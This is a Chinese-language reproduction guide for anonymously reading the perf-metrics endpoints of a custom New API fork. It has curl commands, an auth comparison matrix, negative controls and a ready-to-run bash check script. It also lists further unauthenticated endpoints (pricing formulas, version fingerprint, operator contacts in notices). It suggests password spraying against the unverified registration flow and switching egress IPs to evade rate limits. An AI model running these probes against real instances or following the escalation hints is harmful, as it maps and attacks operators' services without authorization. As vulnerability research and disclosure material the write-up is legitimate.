# New API 定制分支 perf-metrics 族漏装配鉴权 / 配套信息泄露面 —— 可复现验证

## 前置条件

- 目标：New API 定制分支实例（本例响应头 `x-new-api-version: 2026.11.12-model-health-reset`），入口 `https://<TARGET>/`。
- 无需任何登录态 / Cookie / Authorization，匿名直连即可复现。
- 本机有 HTTP 代理时务必加 `--noproxy '*'`，否则会拿到出口代理页面导致结论全错。
- 端点出处：目标站 dashboard bundle `/static/js/async/*.js`，模块 48145 内
  `FH.get("/api/perf-metrics/summary", ...)` 与 `FH.get("/api/perf-metrics", {params:{model, hours}})`。
- 节流：请求间隔 ≥2s；New API 默认按 IP 固定窗口限速 20 次/20 分钟，命中 `429 + Retry-After` 立即停手。
- 通用面枚举与源码鉴权对照见同库条目 id:7《New API / one-api 未授权面枚举与源码鉴权对照审计清单》。

## 1. 核心判据：匿名读性能汇总

```bash
curl -sS --noproxy '*' 'https://<TARGET>/api/perf-metrics/summary?hours=24'
```

判据：HTTP 200，body 形如

```json
{"data":{"summary":{"avg_latency_ms":1081657,"success_rate":53.91,"avg_tps":0},
         "window_start":1794387600,"window_end":1794472303,
         "models":[{"model_name":"<上游型号A>","avg_latency_ms":1151987,
                    "success_rate":43.97,"avg_tps":0,
                    "recent_success_series":["...","..."]}]}}
```

`data.models` 即全站模型清单，带 `success_rate / avg_latency_ms / avg_tps` 与近期时序。
模型名普遍带供应商/渠道前缀（TT / 稳定 / 特价满血 / 官方按条 / 独家 / H3 / grok-imagine / wan3.0 / dola 等），
可直接还原运营商的上游拿货渠道结构。

## 2. hours 参数可控：拉长窗口枚举全量型号

```bash
curl -sS --noproxy '*' 'https://<TARGET>/api/perf-metrics/summary?hours=1'
curl -sS --noproxy '*' 'https://<TARGET>/api/perf-metrics/summary?hours=24'
curl -sS --noproxy '*' 'https://<TARGET>/api/perf-metrics/summary?hours=8760'
```

实测响应体量：`1h ≈ 1873B` / `24h ≈ 11467B` / `8760h ≈ 57548B`。
`hours=8760`（近一年）返回 44 个模型，`hours=24` 返回 26 个 —— 说明参数完全可控、无上限钳制，
历史下架过的型号也能枚举出来。

## 3. 单模型明细端点

```bash
curl -sS --noproxy '*' -G 'https://<TARGET>/api/perf-metrics' \
  --data-urlencode 'model=<模型名>' --data-urlencode 'hours=24'
```

判据：HTTP 200，返回

```json
{"data":{"model_name":"<模型名>","series_schema":"dbcd0a3c01b55203",
         "summary":{...},
         "series":[{"ts":1794412800,"avg_ttft_ms":0,"avg_latency_ms":1735666,
                    "success_rate":66.67,"avg_tps":0}]}}
```

`series` 为逐小时时序，可推断上游何时掉速、何时切渠道。
注意：请求不存在的模型返回 200 + 空结构（181B），**没有存在性 oracle**，不要靠回显差异判断模型是否存在。

## 4. 三身份对照矩阵（定性关键）

同一 URL、同一出口、间隔 ≥2s：

| 身份 | 请求 | 结果 |
|---|---|---|
| 完全匿名（无 Authorization/Cookie） | GET /api/perf-metrics/summary?hours=24 | 200 / 11467B |
| uid=1195, role=1 的普通用户 JWT | 同上 | 200 / 11467B（同长） |
| 837 分组 unlimited_quota 的 sk 令牌 | 同上 | 200 / 11467B（同长） |

匿名与登录态返回完全一致 → 说明不存在"按角色裁剪"，而是整族根本没挂鉴权中间件。

## 5. 阴性对照：同批管理族端点（务必一起打，用来定性）

```bash
for p in /api/channel/ops /api/channel/disabled /api/channel/status \
         /api/system-info/instances /api/option/channel_affinity_cache \
         /api/log/channel_affinity_usage_cache /api/data/flow /api/data/users /api/models; do
  curl -sS --noproxy '*' -o /dev/null -w "%{http_code} $p\n" "https://<TARGET>$p"
done
```

实测口径：

- 匿名 → `401 / 91B` `{"code":"AUTH_UNAUTHORIZED","message":"Unauthorized, invalid access token","success":false}`
- role=1 → `403 / 104B` `{"code":"AUTH_INSUFFICIENT_PRIVILEGE",...}`
- `/api/channel/?p=1&size=100`、`/api/option/`、`/api/models` 匿名同样 401。

结论：该实例鉴权中间件是健全的，perf-metrics 族属**局部漏装配**，
不是"HeaderNavModules 为空导致全局默认公开"，也不是鉴权绕过。

## 6. 定性 / 定级

- 泄漏：全站模型代号（含上游渠道命名）、成功率、延迟、TTFT、TPS、逐小时时序、series_schema。
- 未泄漏：`channel id / base_url / key / sk- / 上游账号邮箱 / 额度`（对响应体 grep
  `channel|base_url|key|sk-|upstream|account|quota` 零命中）。
- 因此定级 **medium**：可匿名测绘运营商全部型号与上游稳定性，为后续选型/攻击面分析提供情报，但无凭据外泄。

## 7. 同实例其余匿名可读面（顺带取证，同一批请求里做掉）

### 7.1 /api/pricing —— 全量计费公式

```bash
curl -sS --noproxy '*' 'https://<TARGET>/api/pricing'
```

判据：200（≈28KB），`data` 每项含 `model_name / description / tags / billing_mode=billing_expr` /
`billing_expr`（如 `tier("base", u("video_seconds") * 0.026301369863)`）/ `pricing_version`(hash) / `owner_by` / `supported_endpoint_types`。
价值：直接还原按视频秒数计价的成本结构。

### 7.2 /api/status —— 实例配置与版本指纹

```bash
curl -sS -i --noproxy '*' 'https://<TARGET>/api/status'
```

判据：响应头 `x-new-api-version` 给版本（据此选源码 tag）；body 含
`register_enabled / email_verification / turnstile_check / quota_per_unit / price / setup`。
`email_verification=false + turnstile_check=false` 说明注册链无邮件验证、无图形码 —— 可直接接弱口令喷洒（参见同库 id:610）。

### 7.3 /api/user/groups —— 分组倍率

```bash
curl -sS --noproxy '*' 'https://<TARGET>/api/user/groups'
```

判据：200 `{"data":{"GPT":{"ratio":1},"default":{"ratio":1}}}`。

### 7.4 /api/notices —— 运营方联系方式

```bash
curl -sS --noproxy '*' 'https://<TARGET>/api/notices'
```

判据：200（≈767B），公告 content 含站内联系账号/微信与灰度定价话术（"该账户联系站长""按条4米 4.5米 可小跑"）。
注意：id:7 清单里只有 `/api/notice`（单数），该 fork 额外暴露复数版 `/api/notices`，两处都值得打。

## 8. 一键复核脚本

```bash
#!/usr/bin/env bash
# 用法: T=https://<TARGET> bash perf_metrics_check.sh
T=${T:-https://<TARGET>}
C="curl -sS --noproxy * --max-time 15"
echo "== [1] 匿名 perf-metrics/summary (24h)"
$C -o /tmp/pm24.json -w 'HTTP %{http_code} | %{size_download}B\n' "$T/api/perf-metrics/summary?hours=24"
grep -o '"model_name":"[^"]*"' /tmp/pm24.json | wc -l | xargs echo "models(24h):"
sleep 2
echo "== [2] 8760h 全量"
$C -o /tmp/pm8760.json -w 'HTTP %{http_code} | %{size_download}B\n' "$T/api/perf-metrics/summary?hours=8760"
grep -o '"model_name":"[^"]*"' /tmp/pm8760.json | wc -l | xargs echo "models(8760h):"
sleep 2
echo "== [3] 阴性对照"
for p in /api/channel/ops /api/system-info/instances /api/models /api/channel/disabled /api/data/users; do
  $C -o /dev/null -w "%{http_code} $p\n" "$T$p"; sleep 2
done
echo "== [4] 敏感字段检查"
grep -oE 'channel|base_url|sk-|"key"|upstream|account|quota' /tmp/pm8760.json | sort -u
```

判读：`[1][2]` 200 且 `[3]` 401/403 + `[4]` 零命中 → 定级 medium 的未授权读取成立。

## 9. 失败常见原因

1. `429 + Retry-After` → 按 IP 固定窗口限速（默认 20 次/20 分钟），停手换出口或等退避，勿硬打。
2. perf-metrics 也返回 401/403 → 该实例已把整族挂上鉴权（已修），本条不成立，转打 id:7 清单其余端点。
3. 拿到非目标页面 / 出口代理页 → 本地 HTTP 代理污染结论，加 `--noproxy '*'` 重试。
4. `/api/notices` 404 → 该 fork 未实现复数端点，退回 `/api/notice`（单数）。
5. 模型名乱码 → 是 UTF-8 中文前缀，别用 GBK 终端；用 `python3 -c "import json;..."` 解析而不是 grep。
6. 单模型端点请求不存在型号返回 200 空体 → 正常，无 oracle，别据此判断接口失效。

## 10. 采集落盘建议

- `summary_anon.raw` / `summary_8760.raw` / `perf_single.raw` / `results_ctrl.jsonl`（阴性对照逐条状态码+长度）
- 端点出处截图或 bundle 片段（模块 48145 的 FH.get 调用）作为"入口来自前端"的证据链。